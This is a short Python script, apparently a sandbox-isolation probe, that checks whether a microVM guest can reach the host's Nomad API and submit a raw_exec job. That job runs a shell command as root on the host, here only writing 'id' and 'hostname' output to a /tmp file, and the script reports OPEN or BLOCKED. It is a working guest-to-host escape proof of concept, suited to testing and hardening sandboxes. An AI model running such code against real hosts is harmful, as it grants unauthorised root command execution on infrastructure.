# Run INSIDE a Nomad-started microVM. If the guest can reach the Nomad HTTP API on the host
# (dev agent: no ACLs, raw_exec enabled), it can submit a job that runs as root on the host.
import json, sys, time, urllib.request
API = "http://192.168.127.1:4646"
job = {"Job": {"ID": "from-guest", "Name": "from-guest", "Type": "batch", "Datacenters": ["dc1"],
  "TaskGroups": [{"Name": "g", "Tasks": [{"Name": "t", "Driver": "raw_exec",
    "Config": {"command": "/bin/sh", "args": ["-c", "id > /tmp/written-by-guest; hostname >> /tmp/written-by-guest"]},
    "Resources": {"CPU": 50, "MemoryMB": 32}}]}]}}
try:
    r = urllib.request.urlopen(urllib.request.Request(API + "/v1/jobs", json.dumps(job).encode(), {"Content-Type": "application/json"}), timeout=3)
    print("OPEN     submit raw_exec job to host Nomad:", r.status, json.load(r).get("EvalID"))
except Exception as e:
    print("BLOCKED  submit raw_exec job to host Nomad:", type(e).__name__, str(e)[:80])
